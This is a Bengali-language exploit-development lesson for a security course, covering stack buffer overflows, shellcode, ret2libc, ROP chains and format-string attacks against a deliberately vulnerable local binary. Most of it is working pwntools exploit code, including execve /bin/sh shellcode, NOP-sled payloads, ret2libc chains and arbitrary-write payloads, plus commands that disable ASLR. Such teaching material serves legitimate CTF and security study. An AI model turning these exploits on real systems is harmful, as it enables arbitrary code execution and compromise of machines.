# ক্লাস ২৬: Exploit Development — Buffer Overflow, ROP, Shellcode, ASLR Bypass 💣

> **লেভেল:** Expert | **সময়:** ৮ ঘণ্টা | **পূর্বশর্ত:** C, Assembly, GDB (ক্লাস ২৫)

---

## 🎯 এই ক্লাসে যা শিখব

- Stack buffer overflow (32-bit ও 64-bit)
- EIP/RIP control
- Shellcode writing
- Return-Oriented Programming (ROP)
- ASLR, NX/DEP, Stack Canaries bypass
- ret2libc
- pwntools automation
- Format string exploits

---

## 🏗️ Memory Layout

```
High address
┌─────────────────┐
│  Kernel Space   │
├─────────────────┤
│  Stack          │ ← grows DOWN (rsp points here)
│  (local vars)   │
│  return address │
│  saved rbp      │
│  local vars     │
├─────────────────┤
│    ↓            │
│  (unused)       │
│    ↑            │
├─────────────────┤
│  Heap           │ ← grows UP (malloc here)
├─────────────────┤
│  .bss           │ ← uninitialized globals
│  .data          │ ← initialized globals
│  .text          │ ← code (executable)
├─────────────────┤
│  (libs, etc.)   │
└─────────────────┘
Low address

Stack frame:
┌─────────────────┐  ← Higher address
│  old rsp args   │
│  return address │  ← We want to overwrite this!
│  saved rbp      │
│  local var 2    │
│  local var 1    │
│  buffer[64]     │  ← vulnerable buffer starts here
└─────────────────┘  ← Lower address (rsp points here)
```

---

## 🔓 Security Features

```bash
# Check security features:
checksec --file=binary
# or pwndbg: checksec

# Output example:
# RELRO:    Partial RELRO
# STACK CANARY: No canary found     ← no canary!
# NX:       NX enabled              ← no exec stack
# PIE:      No PIE (0x400000)       ← fixed address!
# ASLR:     Enabled                 ← check /proc/sys/kernel/randomize_va_space

# Disable ASLR for testing:
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space

# Compile without protections (for learning):
gcc -o vuln vuln.c -fno-stack-protector -z execstack -no-pie -m32
# -fno-stack-protector = no canary
# -z execstack = executable stack (no NX)
# -no-pie = no PIE (fixed address)
# -m32 = 32-bit binary
```

---

## 💥 Classic Stack Buffer Overflow (32-bit)

```c
// Vulnerable program: vuln.c
#include <stdio.h>
#include <string.h>

void vuln() {
    char buffer[64];
    gets(buffer);  // DANGEROUS! No bounds check!
    printf("You entered: %s\n", buffer);
}

int main() {
    vuln();
    return 0;
}
// Compile: gcc -o vuln vuln.c -fno-stack-protector -z execstack -no-pie -m32
```

```python
#!/usr/bin/env python3
# Step 1: Find offset to EIP
# Generate cyclic pattern:
from pwn import *

io = process('./vuln')
io.sendline(cyclic(200))  # send 200-byte cyclic pattern
io.wait()
# Get core dump offset:
core = io.corefile
print(f"EIP = {hex(core.eip)}")
print(f"Offset = {cyclic_find(core.eip)}")
# Or manually: check EIP value in GDB → cyclic_find(0x61616162)

# Step 2: Build exploit
OFFSET = 76  # found from pattern
EIP_OVERWRITE = 0xdeadbeef  # test

payload = b"A" * OFFSET + p32(EIP_OVERWRITE)
print(payload)

# Step 3: Find JMP ESP (for shellcode)
# In GDB:
# (pwndbg) rop --jmp esp
# In ROPgadget:
# ROPgadget --binary vuln --rop | grep "jmp esp"
JMP_ESP = 0x08048XXX  # address of "jmp esp" gadget

# Step 4: Shellcode (execve /bin/sh)
shellcode = asm(shellcraft.sh())

# Step 5: Final exploit
from pwn import *
context.arch = 'i386'

OFFSET = 76
JMP_ESP = 0x08048456  # your found address

shellcode = asm(shellcraft.sh())
padding = b"\x90" * 20  # NOP sled

payload = b"A" * OFFSET
payload += p32(JMP_ESP)   # overwrite EIP → jmp esp
payload += padding         # NOP sled
payload += shellcode       # shellcode

io = process('./vuln')
io.sendline(payload)
io.interactive()
# → Shell!
```

---

## 🏋️ 64-bit Buffer Overflow

```python
# 64-bit different:
# - RIP instead of EIP (8 bytes)
# - Only 48-bit virtual addresses (0x0000xxxxxxxxxxxx)
# - Calling convention: rdi, rsi, rdx... (not stack)
# - Null bytes in addresses = problem!
# - Usually PIE + ASLR enabled

from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

# Find offset:
io = process('./vuln64')
gdb.attach(io, "break *main+50")  # attach GDB

payload = cyclic(200)
io.sendline(payload)
io.wait()

core = io.corefile
rsp_val = core.rsp
offset = cyclic_find(core.read(rsp_val, 8), n=8)
print(f"Offset to RIP: {offset}")
```

---

## 🔗 ret2libc (Bypass NX/DEP)

```python
# NX enabled → can't execute shellcode on stack
# Solution: Return to libc functions!
# Call system("/bin/sh") using existing code

# Need:
# 1. Offset to return address
# 2. Address of system()
# 3. Address of "/bin/sh" string
# 4. ROP gadget: pop rdi; ret (to set argument!)

from pwn import *

binary = ELF('./vuln', checksec=False)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

context.arch = 'amd64'

# If no ASLR:
OFFSET = 72
POP_RDI = 0x401234   # gadget: pop rdi; ret → from ROPgadget
RET = 0x40101a       # ret gadget (stack alignment for Ubuntu)
SYSTEM = libc.symbols['system']
BINSH = next(libc.search(b'/bin/sh'))
LIBC_BASE = 0x7ffff7de0000  # base address (from GDB vmmap)

# libc addresses = base + offset
SYSTEM_ADDR = LIBC_BASE + SYSTEM
BINSH_ADDR = LIBC_BASE + BINSH

payload = b"A" * OFFSET
payload += p64(POP_RDI)      # pop rdi; ret
payload += p64(BINSH_ADDR)   # rdi = "/bin/sh" address
payload += p64(RET)           # stack alignment (Ubuntu)
payload += p64(SYSTEM_ADDR)  # call system@libc

io = process('./vuln')
io.sendline(payload)
io.interactive()

# If ASLR enabled → leak libc address first!
# Use format string or info leak to get libc address
# Then calculate offset to system/binsh
```

---

## 🔧 ROPgadget ও pwntools

```bash
# ══════════════════════════════════════
# ROPGADGET
# ══════════════════════════════════════
# Find all gadgets in binary:
ROPgadget --binary vuln

# Specific gadgets:
ROPgadget --binary vuln --rop | grep "pop rdi"
ROPgadget --binary libc.so.6 --rop | grep "pop rdi"
ROPgadget --binary vuln | grep "ret"        # just ret
ROPgadget --binary vuln | grep "jmp esp"    # jmp esp (32-bit)

# Full ROP chain generation (sometimes works!):
ROPgadget --binary vuln --rop --badbytes 00  # avoid null bytes

# ══════════════════════════════════════
# ROPPER (alternative)
# ══════════════════════════════════════
pip3 install ropper
ropper --file vuln --search "pop rdi"

# ══════════════════════════════════════
# PWNTOOLS COMPLETE REFERENCE
# ══════════════════════════════════════
from pwn import *

# Process/socket:
io = process('./vuln')           # local
io = remote('target.com', 1337) # network
io = ssh(host='target.com', user='user', password='pass')

# GDB attach:
gdb.attach(io, 'break main\ncontinue')  # attach GDB mid-exploit

# Send:
io.send(b'data')         # no newline
io.sendline(b'data')     # with newline
io.sendafter(b'prompt:', b'data')       # wait for prompt then send
io.sendlineafter(b'Enter:', b'data')

# Receive:
io.recv(100)             # receive 100 bytes
io.recvline()            # receive until newline
io.recvuntil(b'token:')  # receive until pattern
io.recvall()             # receive everything

# Pack/unpack:
p32(0xdeadbeef)          # pack 32-bit little-endian → bytes
p64(0xdeadbeef)          # pack 64-bit little-endian → bytes
u32(b'\xef\xbe\xad\xde') # unpack to integer
u64(b'\xef\xbe\xad\xde\x00\x00\x00\x00')

# Cyclic:
cyclic(200)              # generate 200-byte cyclic
cyclic_find(b'aaab')     # find offset (32-bit)
cyclic_find(0x61616162)  # from register value

# Shellcode:
asm(shellcraft.sh())                    # /bin/sh shellcode
asm(shellcraft.linux.sh())             # same
asm(shellcraft.execve('/bin/sh', [], [])) # explicit

# ELF:
elf = ELF('./binary')
elf.symbols['main']      # address of main
elf.got['printf']        # GOT entry for printf
elf.plt['printf']        # PLT entry for printf

# ROP:
rop = ROP(elf)
rop.call('system', ['/bin/sh'])
print(rop.dump())
rop.chain()              # bytes

# Logging:
log.info(f"Address: {hex(addr)}")
log.success("Got shell!")
log.failure("Exploit failed")
```

---

## 📝 Format String Exploits

```c
// Vulnerable: printf(user_input);  // BAD!
// Safe:       printf("%s", user_input);  // GOOD

// Format string specifiers:
// %p → print pointer (dump stack!)
// %x → print hex
// %s → print string
// %n → WRITE number of printed chars to address!
```

```python
from pwn import *

# ══════════════════════════════════════
# READ: Dump stack
# ══════════════════════════════════════
io = process('./vuln_fmt')
io.sendline(b"%p " * 20)  # dump 20 pointers from stack
output = io.recvline()
# Find addresses of interest (libc, binary, stack)

# Find offset to our input:
io = process('./vuln_fmt')
io.sendline(b"AAAA" + b".%p" * 20)
output = io.recvline().decode()
# Find "0x41414141" in output → that's our offset!
# Example: position 6 → use %6$p to directly access!

# ══════════════════════════════════════
# WRITE: Arbitrary write with %n
# ══════════════════════════════════════
# %n writes number of bytes printed to address in stack
# Use pwntools fmtstr_payload for automatic:

io = process('./vuln_fmt')

target_addr = 0x804a020  # GOT entry or .bss
target_value = 0x41414141  # what to write

payload = fmtstr_payload(
    offset=6,          # stack offset to our input
    writes={target_addr: target_value}
)
io.sendline(payload)
# → writes 0x41414141 to target_addr!
```

---

## 🐚 Shellcode Writing

```python
# pwntools shellcode:
from pwn import *
context.arch = 'amd64'
context.os = 'linux'

# Pre-built:
sc = shellcraft.sh()
print(sc)            # view assembly
shell = asm(sc)      # compile to bytes

# Custom shellcode:
sc = """
    xor rdi, rdi
    push rdi
    mov rdi, 0x68732f2f6e69622f   ; /bin//sh
    push rdi
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 59                    ; execve syscall
    syscall
"""
shell = asm(sc, arch='amd64', os='linux')

# Test shellcode:
io = process(['python3', '-c',
    f'import sys; sys.stdout.buffer.write({shell})'])
io.interactive()
```

---

## ✅ চেকলিস্ট

- [ ] 32-bit buffer overflow করে EIP control করেছি
- [ ] Shellcode inject করে shell পেয়েছি
- [ ] ret2libc করে NX bypass করেছি
- [ ] ROP chain তৈরি করেছি (ROPgadget)
- [ ] pwntools দিয়ে exploit script লিখেছি
- [ ] Format string দিয়ে memory read করেছি
- [ ] picoCTF/pwnable.kr buffer overflow challenges solve করেছি
- [ ] checksec দিয়ে security features analyze করেছি
